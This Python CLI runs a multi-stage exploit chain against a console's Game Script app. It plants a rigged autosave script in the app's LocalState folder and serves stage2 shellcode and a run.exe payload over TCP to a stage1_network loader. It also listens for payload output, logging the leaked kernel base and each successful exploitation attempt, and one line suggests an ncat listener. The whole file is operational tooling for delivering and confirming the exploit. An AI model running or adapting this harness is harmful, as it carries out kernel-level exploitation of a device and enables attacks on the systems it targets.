#!/usr/bin/env python3
"""Host CLI for the Tier 1 SystemOS bootstrap. Subcommands: stage, serve, run, collect, status."""
from __future__ import annotations

import argparse
import codecs
from datetime import datetime, timezone
import hashlib
import ipaddress
import json
import os
from pathlib import Path
import re
import socket
import struct
import sys
import time

ROOT = Path(__file__).resolve().parents[1]
ARTIFACTS = ROOT / "vendor" / "collateral-damage" / "solstice_artifacts"
OUT = ROOT / "out"
LOG = ROOT / "logs" / "attempts.jsonl"
LOCALSTATE = Path(
    r"Q:\Users\UserMgr0\AppData\Local\Packages"
    r"\27878ConstantineTarasenko.458004FD2C47C_c8b3w9r5va522\LocalState"
)
AUTOSAVE = "gamescript_autosave.txt"
AUTOSAVE_NETWORK = "gamescript_autosave_network.txt"
STAGE2_NAME = "stage2.bin"
RUN_NAME = "run.exe"
PAYLOAD_SERVER_NAME = "payload_server_win_x64.exe"
FILE_PORT = 8080
PAYLOAD_PORT = 7070
MAX_FILE_NAME = 20  # shellcode_stage1_network rejects name_len >= 20

HOST_IP_LINE = re.compile(r'(?m)^([ \t]*var[ \t]+host_ip[ \t]*=[ \t]*)"[^"\r\n]*"')


def sha256_file(path: Path) -> str:
    digest = hashlib.sha256()
    with path.open("rb") as stream:
        for block in iter(lambda: stream.read(1024 * 1024), b""):
            digest.update(block)
    return digest.hexdigest()


def first_existing(paths):
    for path in paths:
        if path.is_file():
            return path
    return None


def resolve_autosave(route: str):
    name = AUTOSAVE if route == "A" else AUTOSAVE_NETWORK
    return first_existing([ROOT / name, ARTIFACTS / name])


def resolve_stage2(override=None):
    if override is not None:
        return Path(override)
    return first_existing([ROOT / STAGE2_NAME, ARTIFACTS / STAGE2_NAME, OUT / STAGE2_NAME])


def resolve_run(override=None):
    if override is not None:
        return Path(override)
    return first_existing([OUT / RUN_NAME, ROOT / RUN_NAME,
                           ROOT / "vendor" / "collateral-damage" / "out" / RUN_NAME])


def resolve_payload_server():
    return first_existing([ROOT / PAYLOAD_SERVER_NAME, ARTIFACTS / PAYLOAD_SERVER_NAME])


def iso_now() -> str:
    return datetime.now(timezone.utc).isoformat(timespec="seconds")


def next_attempt_number() -> int:
    highest = 0
    if LOG.is_file():
        try:
            for line in LOG.read_text(encoding="utf-8", errors="replace").splitlines():
                if not line.strip():
                    continue
                try:
                    row = json.loads(line)
                except ValueError:
                    continue
                attempt = row.get("attempt_n") if isinstance(row, dict) else None
                if type(attempt) is int and attempt > highest:
                    highest = attempt
        except OSError:
            pass
    return highest + 1


def ledger_record(outcome: str, *, build="unknown", tier=1, route=None,
                  attempt_n=None, duration_ms=None, kernel_base=None,
                  payload_sha256=None, notes="") -> dict:
    return {
        "ts": iso_now(),
        "build": build,
        "tier": tier,
        "route": route,
        "attempt_n": next_attempt_number() if attempt_n is None else attempt_n,
        "outcome": outcome,
        "duration_ms": duration_ms,
        "kernel_base": kernel_base,
        "payload_sha256": payload_sha256,
        "notes": notes,
    }


def append_log(record: dict) -> None:
    LOG.parent.mkdir(parents=True, exist_ok=True)
    with LOG.open("a", encoding="utf-8", newline="\n") as stream:
        stream.write(json.dumps(record) + "\n")


def valid_host_ip(value: str) -> bool:
    try:
        address = ipaddress.ip_address(value)
    except ValueError:
        return False
    return (type(address) is ipaddress.IPv4Address
            and not (address.is_loopback or address.is_unspecified or address.is_multicast))


def detect_host_ip():
    candidates = []
    try:
        with socket.socket(socket.AF_INET, socket.SOCK_DGRAM) as probe:
            probe.connect(("10.255.255.255", 1))
            candidates.append(probe.getsockname()[0])
    except OSError:
        pass
    try:
        for info in socket.getaddrinfo(socket.gethostname(), None, socket.AF_INET):
            candidates.append(info[4][0])
    except OSError:
        pass
    unique = []
    for candidate in candidates:
        if candidate not in unique:
            unique.append(candidate)
    for prefer_routable in (True, False):
        for candidate in unique:
            if not valid_host_ip(candidate):
                continue
            address = ipaddress.IPv4Address(candidate)
            if prefer_routable and address.is_link_local:
                continue
            return candidate
    return None


def choose_host_ip(raw):
    if raw:
        if not valid_host_ip(raw):
            raise ValueError(f"--host-ip must be a usable IPv4 address, not {raw!r}")
        return raw
    found = detect_host_ip()
    if not found:
        raise ValueError("could not detect a LAN IPv4 address; pass --host-ip IP")
    return found


def render_autosave(source: Path, host_ip: str) -> bytes:
    raw = source.read_bytes()
    has_bom = raw.startswith(b"\xef\xbb\xbf")
    text = raw.decode("utf-8-sig")
    rendered, count = HOST_IP_LINE.subn(lambda match: f'{match.group(1)}"{host_ip}"', text, count=1)
    if count != 1:
        raise ValueError(f"expected one host_ip assignment in {source}")
    encoded = rendered.encode("utf-8")
    return (b"\xef\xbb\xbf" + encoded) if has_bom else encoded


def cmd_stage(args) -> int:
    if args.route == "B":
        source = resolve_autosave("B")
        if source is None:
            print(f"MISS {AUTOSAVE_NETWORK} (looked in repo root and {ARTIFACTS})", file=sys.stderr)
            return 1
        try:
            host_ip = choose_host_ip(args.host_ip)
            rendered = render_autosave(source, host_ip)
        except (OSError, ValueError) as exc:
            print(f"stage B: {exc}", file=sys.stderr)
            return 1
        if hasattr(sys.stdout, "buffer"):
            sys.stdout.buffer.write(rendered)
            if not rendered.endswith(b"\n"):
                sys.stdout.buffer.write(b"\n")
            sys.stdout.buffer.flush()
        else:
            sys.stdout.write(rendered.decode("utf-8"))
            if not rendered.endswith(b"\n"):
                sys.stdout.write("\n")
            sys.stdout.flush()
        print(f"[route B] rendered {source} for host_ip {host_ip}", file=sys.stderr)
        print("Type this into Game Script, then run: python tools/sx.py serve "
              "(or payload_server_win_x64.exe --stage2 stage2.bin --run out/run.exe)", file=sys.stderr)
        print("and in another terminal: python tools/sx.py run (or ncat -lvnp 7070)", file=sys.stderr)
        return 0

    sources = {
        AUTOSAVE: resolve_autosave("A"),
        STAGE2_NAME: resolve_stage2(args.stage2),
        RUN_NAME: resolve_run(args.run),
    }
    missing = []
    for name, source in sources.items():
        if source is not None and source.is_file():
            print(f"ok   {name} <- {source}")
        else:
            print(f"MISS {name}" + (f" <- {source}" if source is not None else ""))
            missing.append(name)
    try:
        host_ip = choose_host_ip(args.host_ip)
    except ValueError as exc:
        print(f"stage A: {exc}", file=sys.stderr)
        return 1
    target_dir = Path(args.target) if args.target is not None else LOCALSTATE
    print(f"target: {target_dir}")
    print(f"host_ip: {host_ip}")
    if missing:
        print("missing staging sources: " + ", ".join(missing), file=sys.stderr)
        return 1
    if args.dry_run:
        print("dry-run: no files copied")
        return 0
    if not target_dir.is_dir():
        print(f"LocalState not reachable: {target_dir}", file=sys.stderr)
        return 1
    try:
        payloads = {
            AUTOSAVE: render_autosave(sources[AUTOSAVE], host_ip),
            STAGE2_NAME: sources[STAGE2_NAME].read_bytes(),
            RUN_NAME: sources[RUN_NAME].read_bytes(),
        }
        for name in (AUTOSAVE, STAGE2_NAME, RUN_NAME):
            target = target_dir / name
            data = payloads[name]
            if target.is_symlink():
                raise ValueError(f"refusing to overwrite symlink: {target}")
            if target.exists() and not target.is_file():
                raise ValueError(f"staging target is not a regular file: {target}")
            if target.is_file() and target.read_bytes() == data:
                print(f"unchanged {name}")
                continue
            temp = target.with_name(f".{target.name}.{os.getpid()}.tmp")
            try:
                temp.write_bytes(data)
                os.replace(temp, target)
            finally:
                if temp.exists():
                    temp.unlink()
            print(f"copied {name} ({len(data)} bytes)")
    except (OSError, ValueError) as exc:
        print(f"stage A: {exc}", file=sys.stderr)
        return 1
    return 0


def _serve_payloads(args, files) -> int:
    listener = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    try:
        listener.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        listener.bind((args.host, args.port))
        listener.listen(5)
        actual_port = listener.getsockname()[1]
        print(f"file server listening on {args.host}:{actual_port} (port={actual_port})", flush=True)
        print("waiting for stage1_network connection; payload logger on 7070 is separate", flush=True)
        while True:
            connection, peer = listener.accept()
            with connection:
                print(f"connection from {peer[0]}:{peer[1]}", flush=True)
                try:
                    for name, data in files:
                        if args.framing == "legacy":
                            connection.sendall(struct.pack(">I", len(data)) + data)
                        else:
                            name_bytes = name.encode("ascii")
                            header = struct.pack(">II", len(data), len(name_bytes))
                            connection.sendall(header + name_bytes + data)
                        print(f"sent {name} {len(data)} bytes", flush=True)
                    if args.framing == "legacy":
                        print("sent legacy length-prefixed payloads; waiting for new connection", flush=True)
                    else:
                        connection.sendall(b"\x00" * 8)
                        print("sent terminator; waiting for new connection", flush=True)
                except OSError as exc:
                    print(f"connection from {peer[0]}:{peer[1]} aborted: {exc}; waiting for new connection", flush=True)
            if args.once:
                return 0
    finally:
        listener.close()


def cmd_serve(args) -> int:
    stage2 = resolve_stage2(args.stage2)
    run = resolve_run(args.run)
    missing = []
    files = []
    for label, source in ((STAGE2_NAME, stage2), (RUN_NAME, run)):
        if source is None or not source.is_file():
            print(f"MISS {label}" + (f" <- {source}" if source is not None else ""), file=sys.stderr)
            missing.append(str(source) if source is not None else label)
        else:
            files.append((label, source))
    if args.srv is not None:
        srv = Path(args.srv)
        if not srv.is_file():
            print(f"MISS srv.exe <- {srv}", file=sys.stderr)
            missing.append(str(srv))
        else:
            files.append(("srv.exe", srv))
    if missing:
        print("cannot serve missing payload files", file=sys.stderr)
        return 1
    for name, source in files:
        if len(name.encode("ascii")) >= MAX_FILE_NAME:
            print(f"file name too long for stage1_network: {name}", file=sys.stderr)
            return 1
        print(f"{name}: {source} bytes={source.stat().st_size} sha256={sha256_file(source)}")
    print(f"listen: {args.host}:{args.port}")
    if args.framing == "legacy":
        print("framing: legacy prebuilt-artifact wire format: big-endian u32 file_len, file bytes; "
              "stage2.bin then run.exe; no names or terminator")
    else:
        print("framing: current vendor source wire format: big-endian u32 file_len, big-endian u32 name_len, "
              "name bytes, file bytes; stage2.bin then run.exe; 8 zero bytes terminator")
    if args.dry_run:
        print("dry-run: no listener started")
        return 0
    try:
        return _serve_payloads(args, [(name, source.read_bytes()) for name, source in files])
    except OSError as exc:
        print(f"serve: {exc}", file=sys.stderr)
        return 1
    except KeyboardInterrupt:
        print("\nserve stopped")
        return 0


def _payload_listener(args) -> int:
    listener = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    try:
        listener.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        listener.bind((args.host, args.port))
        listener.listen(5)
        actual_port = listener.getsockname()[1]
        print(f"payload listener on {args.host}:{actual_port} (port={actual_port})", flush=True)
        print("Console: Game Script -> Show Code Run window -> Run code once", flush=True)
        print("Serve payloads in another terminal: python tools/sx.py serve", flush=True)
        while True:
            connection, peer = listener.accept()
            started = time.monotonic()
            parts = []
            decoder = codecs.getincrementaldecoder("utf-8")("replace")
            print(f"payload connection from {peer[0]}:{peer[1]}", flush=True)
            try:
                with connection:
                    while True:
                        chunk = connection.recv(4096)
                        if not chunk:
                            break
                        text = decoder.decode(chunk)
                        if text:
                            sys.stdout.write(text)
                            sys.stdout.flush()
                            parts.append(text)
                    tail = decoder.decode(b"", final=True)
                    if tail:
                        sys.stdout.write(tail)
                        sys.stdout.flush()
                        parts.append(tail)
            except OSError as exc:
                print(f"\npayload connection error: {exc}", file=sys.stderr, flush=True)
            duration_ms = int((time.monotonic() - started) * 1000)
            transcript = "".join(parts)
            sys.stdout.write("\n")
            sys.stdout.flush()
            if "Exploit succeeded! Running payload!" in transcript:
                stamp = datetime.now(timezone.utc).strftime("%Y%m%dT%H%M%S%fZ")
                transcript_path = ROOT / "logs" / f"transcript-{stamp}.log"
                notes = "console payload completed"
                try:
                    transcript_path.parent.mkdir(parents=True, exist_ok=True)
                    transcript_path.write_text(transcript, encoding="utf-8")
                    notes += f"; transcript {transcript_path.relative_to(ROOT)}"
                except OSError as exc:
                    notes += f"; transcript not saved ({exc})"
                if "S:\\>" in transcript:
                    notes += "; S:\\> prompt observed"
                build_match = re.search(r"Build number:\s*([0-9.]+)", transcript)
                kernel_match = re.search(r"Found likely kernel base:\s*([0-9A-Fa-f]+)", transcript)
                run = resolve_run()
                try:
                    payload_hash = sha256_file(run) if run is not None else None
                except OSError:
                    payload_hash = None
                record = ledger_record(
                    "pass",
                    build=args.build or (build_match.group(1) if build_match else "unknown"),
                    tier=1,
                    route=args.route,
                    duration_ms=duration_ms,
                    kernel_base=kernel_match.group(1) if kernel_match else None,
                    payload_sha256=payload_hash,
                    notes=notes,
                )
                try:
                    append_log(record)
                    print(f"ledger: pass attempt_n={record['attempt_n']} transcript={transcript_path}",
                          flush=True)
                except OSError as exc:
                    print(f"failed to record success: {exc}", file=sys.stderr, flush=True)
            else:
                print("payload closed without the exploit success marker", flush=True)
            if args.once:
                return 0
    finally:
        listener.close()


def cmd_run(args) -> int:
    run = resolve_run()
    if run is not None:
        print(f"run.exe: {run} sha256={sha256_file(run)}")
    else:
        print(f"warning: {RUN_NAME} not found; success ledger will omit payload_sha256", file=sys.stderr)
    print(f"listen: {args.host}:{args.port}")
    print("Console: Game Script -> Show Code Run window -> Run code once")
    if args.dry_run:
        print("dry-run: no listener started")
        return 0
    try:
        return _payload_listener(args)
    except OSError as exc:
        print(f"run: {exc}", file=sys.stderr)
        return 1
    except KeyboardInterrupt:
        print("\nrun stopped")
        return 0


def cmd_collect(args) -> int:
    if not LOG.is_file():
        print("no attempts logged")
        return 0
    sys.stdout.write(LOG.read_text(encoding="utf-8", errors="replace"))
    if LOG.stat().st_size and not LOG.read_bytes().endswith(b"\n"):
        sys.stdout.write("\n")
    return 0


def cmd_status(args) -> int:
    attempts = 0
    if LOG.is_file():
        attempts = sum(1 for line in LOG.read_text(encoding="utf-8", errors="replace").splitlines()
                       if line.strip())
    print(f"root={ROOT}")
    print(f"attempts={attempts}")
    for label, source in (
        (AUTOSAVE, resolve_autosave("A")),
        (AUTOSAVE_NETWORK, resolve_autosave("B")),
        (STAGE2_NAME, resolve_stage2()),
        (RUN_NAME, resolve_run()),
        (PAYLOAD_SERVER_NAME, resolve_payload_server()),
    ):
        print(f"{label}={'ok ' + str(source) if source is not None else 'MISS'}")
    print(f"localstate={'ok ' + str(LOCALSTATE) if LOCALSTATE.is_dir() else 'MISS ' + str(LOCALSTATE)}")
    print(f"host_ip={detect_host_ip() or 'unavailable'}")
    return 0


def build_parser():
    parser = argparse.ArgumentParser(prog="sx", description=__doc__)
    parser.add_argument("--dry-run", action="store_true",
                        help="show planned actions without copying files or binding sockets")
    sub = parser.add_subparsers(dest="command", required=True)

    def add(name, *, mutating=True):
        child = sub.add_parser(name)
        if mutating:
            child.add_argument("--dry-run", action="store_true", default=argparse.SUPPRESS,
                               help="show planned actions without changing state")
        return child

    stage = add("stage")
    stage.add_argument("route", choices=["A", "B"])
    stage.add_argument("--host-ip", help="IPv4 address for line 7 of the autosave script")
    stage.add_argument("--stage2", type=Path, help="override stage2.bin path")
    stage.add_argument("--run", type=Path, help="override run.exe path")
    stage.add_argument("--target", type=Path, help="override LocalState directory")
    stage.set_defaults(fn=cmd_stage)

    serve = add("serve")
    serve.add_argument("--stage2", type=Path, help="override stage2.bin path")
    serve.add_argument("--run", type=Path, help="override run.exe path")
    serve.add_argument("--srv", type=Path, help="optional srv.exe to send after run.exe")
    serve.add_argument("--host", default="0.0.0.0")
    serve.add_argument("--port", type=int, default=FILE_PORT)
    serve.add_argument("--framing", choices=["legacy", "current"], default="legacy",
                       help="wire format: legacy matches the shipped prebuilt stage1_network and "
                            "payload_server_win_x64.exe (default); current matches the vendor source tree")
    serve.add_argument("--legacy", dest="framing", action="store_const", const="legacy",
                       help="alias for --framing legacy")
    serve.add_argument("--current", dest="framing", action="store_const", const="current",
                       help="alias for --framing current")
    serve.add_argument("--once", action="store_true", help="exit after one connection")
    serve.set_defaults(fn=cmd_serve)

    run = add("run")
    run.add_argument("--host", default="0.0.0.0")
    run.add_argument("--port", type=int, default=PAYLOAD_PORT)
    run.add_argument("--route", choices=["A", "B"])
    run.add_argument("--build", help="override build number for a successful ledger entry")
    run.add_argument("--once", action="store_true", help="exit after one connection")
    run.set_defaults(fn=cmd_run)

    add("collect", mutating=False).set_defaults(fn=cmd_collect)
    add("status", mutating=False).set_defaults(fn=cmd_status)
    return parser


def main(argv=None) -> int:
    args = build_parser().parse_args(argv)
    return args.fn(args)


if __name__ == "__main__":
    raise SystemExit(main())
